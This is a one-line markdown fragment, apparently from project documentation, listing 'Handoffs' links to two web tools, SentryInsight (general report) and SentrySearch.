- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)
